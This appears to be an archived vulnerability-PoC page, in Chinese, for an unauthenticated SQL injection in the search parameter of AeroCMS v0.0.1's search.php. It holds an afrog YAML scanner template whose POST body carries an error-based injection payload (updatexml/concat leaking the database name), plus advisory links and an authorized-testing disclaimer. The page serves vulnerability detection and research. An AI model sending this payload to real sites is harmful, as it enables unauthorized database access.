---
title: 'aero-cms-front-end-search-function-sql-Injection: AeroCMS v0.0.1 前端搜索功能sql注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: aerocms_project
product: AeroCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/aero-cms-front-end-search-function-sql-Injection.yaml
biupoc_url: https://poc.biu.life/ti/dGRiDjiWtxx3d8Geh3-XTrNpwEzmgjWP_GnZb1RR_i12hdJn1tpJMwqISNRL9_5emKCH9jn_ztYL6i6oh-i7DrTHiNNgf1xvcPxWjM5CRTBEUpFAeVtqPFCaZWEe0bk_XFP5KMMyBr56c4xtbs2CMITcCSode9E
references:
- https://www.exploit-db.com/exploits/51022
- https://github.com/advisories/GHSA-c4f5-qmmp-6rxm
- https://avd.aliyun.com/detail?id=AVD-2022-45329
- https://www.vulncheck.com/advisories/aero-cms-sql-injection
- https://github.com/advisories/ghsa-6q4m-r7w6-3f7x
- https://www.exploit-db.com/exploits/51083
- https://nvd.nist.gov/vuln/detail/CVE-2022-45329
- https://github.com/advisories/GHSA-q43r-7xx8-jwr7
- https://www.nu11secur1ty.com/2022/08/aerocms-v001-sqli.html
- https://github.com/rdyx0/CVE/blob/master/AeroCMS/AeroCMS-v0.0.1-SQLi/search_sql_injection/search_sql_injection.md
---

# aero-cms-front-end-search-function-sql-Injection: AeroCMS v0.0.1 前端搜索功能sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dGRiDjiWtxx3d8Geh3-XTrNpwEzmgjWP_GnZb1RR_i12hdJn1tpJMwqISNRL9_5emKCH9jn_ztYL6i6oh-i7DrTHiNNgf1xvcPxWjM5CRTBEUpFAeVtqPFCaZWEe0bk_XFP5KMMyBr56c4xtbs2CMITcCSode9E) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AeroCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AeroCMS v0.0.1发现可以通过search.php文件中的search参数进行sql注入。该漏洞允许攻击者在未经身份验证的情况下获得数据库管理员权限并访问数据库信息。

## PoC

```yaml
id: aero-cms-front-end-search-function-sql-Injection

info:
  name: AeroCMS v0.0.1 前端搜索功能sql注入漏洞
  author: daffainfo
  severity: high
  verified: false
  description: |-
    AeroCMS v0.0.1发现可以通过search.php文件中的search参数进行sql注入。该漏洞允许攻击者在未经身份验证的情况下获得数据库管理员权限并访问数据库信息。
  reference:
    - https://github.com/MegaTKC/AeroCMS/issues/8
  tags: aero,sqli
  created: 2025/03/21

rules:
  r0:
    request:
      method: POST
      path: /search.php
      body: "search=%1'and updatexml(1,concat(0x7e,database(),0x7e),0)#"
    expression: response.status == 200 &&  response.body.bcontains(b'~aerocms~')
expression: r0()
```

独立文件：[`pocs/2025/2025_aero-cms-front-end-search-function-sql-injection-aerocms-v0-0-1-前端搜索功能sql注入漏洞.yaml`](../../pocs/2025/2025_aero-cms-front-end-search-function-sql-injection-aerocms-v0-0-1-前端搜索功能sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/aero-cms-front-end-search-function-sql-Injection.yaml
- https://www.exploit-db.com/exploits/51022
- https://github.com/advisories/GHSA-c4f5-qmmp-6rxm
- https://avd.aliyun.com/detail?id=AVD-2022-45329
- https://www.vulncheck.com/advisories/aero-cms-sql-injection
- https://github.com/advisories/ghsa-6q4m-r7w6-3f7x
- https://www.exploit-db.com/exploits/51083
- https://nvd.nist.gov/vuln/detail/CVE-2022-45329
- https://github.com/advisories/GHSA-q43r-7xx8-jwr7
- https://www.nu11secur1ty.com/2022/08/aerocms-v001-sqli.html
- https://github.com/rdyx0/CVE/blob/master/AeroCMS/AeroCMS-v0.0.1-SQLi/search_sql_injection/search_sql_injection.md
